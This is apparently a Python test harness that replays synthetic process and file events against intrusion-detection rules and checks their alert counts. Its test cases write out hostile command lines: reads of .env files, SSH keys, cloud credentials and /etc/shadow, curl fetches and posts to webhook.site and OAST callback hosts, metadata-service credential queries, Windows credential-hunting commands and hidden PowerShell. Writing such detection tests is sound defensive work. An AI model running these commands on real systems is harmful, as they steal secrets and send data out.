"""Replay host activity reported in intrusions that used agentic attack frameworks."""

import argparse
from datetime import timedelta
from pathlib import Path

from advanced_negatives import build_events, correlation_bases, lib, replay
from windows_correlations import START, check_cases, without

FPM = "/usr/sbin/php-fpm8.2"
W3WP = r"C:\Windows\System32\inetsrv\w3wp.exe"
SYS = "C:\\Windows\\System32\\"
PS = SYS + r"WindowsPowerShell\v1.0\powershell.exe"
LNX = {"ParentImage": FPM, "AncestorImages": [FPM], "User": "www-data"}
SSH = {"ParentImage": "/usr/bin/bash", "AncestorImages": ["/usr/bin/bash", "/usr/sbin/sshd"]}


def sh(command, context=LNX):
    return context | {"Image": "/usr/bin/sh", "CommandLine": f"sh -c {command}"}


def cat(path, context=LNX):
    return context | {"Image": "/usr/bin/cat", "CommandLine": f"cat {path}"}


def curl(arguments):
    return LNX | {"Image": "/usr/bin/curl", "CommandLine": f"curl {arguments}"}


def cmd(command):
    return {"Image": SYS + "cmd.exe", "CommandLine": f"cmd.exe /c {command}", "ParentImage": W3WP}


def tool(name, arguments, user=r"CORP\alice"):
    return {"Image": SYS + name, "CommandLine": f"{name} {arguments}", "User": user}


def write(image, target):
    return {"Image": image, "TargetFilename": target}


SHELL = sh("id")
SECRET = cat("/var/www/app/.env")
HOOK = curl("-s https://webhook.site/0b1c/run.sh")
META = curl("http://169.254.169.254/latest/meta-data/iam/security-credentials/app")
CMDKEY = tool("cmdkey.exe", "/list")
FINDSTR = tool("findstr.exe", r"/si password C:\Users\*.config")
REG = tool("reg.exe", r"query HKCU\Software\SimonTatham\PuTTY\Sessions /s")
AUTOSTART = {
    "Image": PS,
    "CommandLine": "powershell.exe -NonInteractive -ep bypass -w hidden -File p.ps1",
    "ParentImage": SYS + "wscript.exe",
    "ParentCommandLine": r"wscript C:\Windows\System32\GroupPolicy\Machine\Scripts\Startup\a.vbs",
}

CASES = {
    "file_event_lnx_database_server_script_write": [
        ("general log to JSP", [write("/usr/sbin/mysqld", "/opt/app/webapps/ROOT/a.jsp")], 1),
        ("postgres COPY to PHP", [write("/usr/lib/postgresql/16/bin/postgres", "/srv/x.php")], 1),
    ],
    "file_event_win_database_server_script_write": [
        ("general log to JSP", [write(r"C:\mysql\bin\mysqld.exe", r"D:\oa\web\a.jsp")], 1),
    ],
    "proc_creation_lnx_webserver_tree_secret_read": [
        ("env file", [SECRET], 1),
        ("env file inside an inline shell", [sh("'cat /var/www/.env;id'")], 1),
        ("cloud credentials", [cat("/root/.aws/credentials")], 1),
        ("SSH key", [cat("/home/deploy/.ssh/id_ed25519")], 1),
        ("relative SSH key", [cat(".ssh/id_rsa")], 1),
        ("gcloud ADC", [cat("/root/.config/gcloud/application_default_credentials.json")], 1),
        ("docker secret", [cat("/run/secrets/db_password")], 1),
        ("SSH public key", [cat("/home/deploy/.ssh/id_ed25519.pub")], 0),
        ("shadow", [cat("/etc/shadow")], 1),
        (
            "two levels below Java",
            [SECRET | {"AncestorImages": ["/usr/bin/sh", "/opt/jdk/bin/java"]}],
            1,
        ),
        ("administrator over SSH", [cat("/var/www/app/.env", SSH)], 0),
        ("ancestors unknown", [without(SECRET, "AncestorImages")], 0),
    ],
    "proc_creation_lnx_webserver_command_burst": [
        ("ten distinct commands", [sh(f"ls /srv/{i}") for i in range(10)], 1),
        ("nine distinct commands", [sh(f"ls /srv/{i}") for i in range(9)], 0),
        ("ten slow commands", [(i * 60, sh(f"ls /srv/{i}")) for i in range(10)], 0),
    ],
    "proc_creation_win_webserver_command_burst": [
        ("ten distinct commands", [cmd(f"dir C:\\{i}") for i in range(10)], 1),
        ("nine distinct commands", [cmd(f"dir C:\\{i}") for i in range(9)], 0),
    ],
    "proc_creation_lnx_webhook_oast_url": [
        ("fetch a script", [HOOK], 1),
        ("post output", [curl("-d @/tmp/o https://webhook.site/0b1c")], 1),
        ("interactsh subdomain", [curl("http://abc123.oast.fun")], 1),
        ("dynamic OAST subdomain", [curl("http://$(whoami).abc123.oast.fun")], 1),
        ("dnslog callback", [curl("http://abc.dnslog.cn")], 1),
        ("lookalike domain", [curl("https://notwebhook.site/a")], 0),
    ],
    "proc_creation_win_webhook_oast_url": [
        ("curl from cmd", [cmd("curl -o %TEMP%\\a.ps1 https://webhook.site/0b1c")], 1),
    ],
    "proc_creation_lnx_webserver_intrusion_chain": [
        ("shell, secret, webhook", [SHELL, SECRET, HOOK], 1),
        ("shell, secret, metadata", [SHELL, SECRET, META], 1),
        ("two steps", [SHELL, SECRET], 0),
        ("one step repeated", [SHELL, sh("whoami"), sh("uptime")], 0),
        ("another account", [SHELL, SECRET, HOOK | {"User": "deploy"}], 0),
        ("outside the window", [SHELL, SECRET, (1801, HOOK)], 0),
        ("account unknown", [without(e, "User") for e in (SHELL, SECRET, HOOK)], 0),
    ],
    "proc_creation_lnx_hunting_batched_discovery": [
        ("batched over SSH", [sh("'id; uname -a; cat /etc/passwd; ip a; ps aux'", SSH)], 1),
        ("four kinds requiring ps aux", [sh("'id; uname -a; cat /etc/passwd; ps aux'", SSH)], 1),
        ("three kinds", [sh("'id; uname -a; ip a'", SSH)], 0),
    ],
    "proc_creation_win_credential_discovery_tool": [
        ("cmdkey", [CMDKEY], 1),
        ("findstr", [FINDSTR], 1),
        ("reg", [REG], 1),
        ("reg quoted password", [tool("reg.exe", 'query HKLM /f "password" /s')], 1),
        ("netsh wlan", [tool("netsh.exe", "wlan show profile name=Corp key=clear")], 1),
    ],
    "proc_creation_win_credential_sweep": [
        ("three tools", [CMDKEY, FINDSTR, REG], 1),
        ("two tools", [CMDKEY, FINDSTR, CMDKEY], 0),
        ("different accounts", [CMDKEY, FINDSTR, REG | {"User": r"CORP\bob"}], 0),
        ("outside the window", [CMDKEY, FINDSTR, (601, REG)], 0),
    ],
    "proc_creation_win_autostart_script_hidden_powershell": [
        ("Group Policy startup script", [AUTOSTART], 1),
        (
            "colon WindowStyle syntax",
            [AUTOSTART | {"CommandLine": "powershell.exe -WindowStyle:Hidden -File p.ps1"}],
            1,
        ),
        (
            "WshShell hidden with ep bypass",
            [AUTOSTART | {"CommandLine": "powershell.exe -NoProfile -ep bypass -File p.ps1"}],
            1,
        ),
        (
            "script in Program Files",
            [AUTOSTART | {"ParentCommandLine": r"wscript.exe C:\Program Files\a.vbs"}],
            0,
        ),
    ],
}

PHP = write(FPM, "/var/www/html/a.php")
ASPX = write(W3WP, r"C:\inetpub\wwwroot\a.aspx")
# (case, script write, shell start, seconds between them, correlation alert count)
WRITE_CASES = {
    "file_event_lnx_webshell_write_then_shell": [
        ("write then shell", PHP, SHELL, 5, 1),
        ("same second write and shell", PHP, SHELL, 0, 1),
        ("another server image", PHP, SHELL | {"ParentImage": "/usr/sbin/apache2"}, 5, 0),
        ("outside the window", PHP, SHELL, 601, 0),
    ],
    "file_event_win_webshell_write_then_shell": [
        ("write then shell", ASPX, cmd("whoami"), 5, 1),
        ("same second write and shell", ASPX, cmd("whoami"), 0, 1),
    ],
}


def check_write_cases(engine, artifact, cases):
    title = artifact.meta["title"]
    file_rule, shell_rule = correlation_bases(artifact)
    for name, script, shell, delay, expected in cases:
        events = []
        for rule, fields, offset in ((file_rule, script, 0), (shell_rule, shell, delay)):
            event = build_events(rule, [{"fields": fields}])[0]
            event["event_time"] = (START + timedelta(seconds=offset)).isoformat()
            events.append(event)
        events.sort(key=lambda event: event["event_time"])
        for sequence, event in enumerate(events, 1):
            event["ingest_seq"] = sequence
        fired = sum(alert["rule.name"] == title for alert in replay(engine, artifact, events))
        if fired != expected:
            raise RuntimeError(f"{title}, {name}: expected {expected} alerts, got {fired}")
    print(f"Passed {len(cases)} replay cases for {title}.")


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--engine", required=True, type=Path)
    engine = parser.parse_args().engine.resolve()
    rules = {artifact.path.stem: artifact for artifact in lib.load_all_artifacts()}
    for name, cases in CASES.items():
        check_cases(engine, rules[name], cases)
    for name, cases in WRITE_CASES.items():
        check_write_cases(engine, rules[name], cases)


if __name__ == "__main__":
    main()
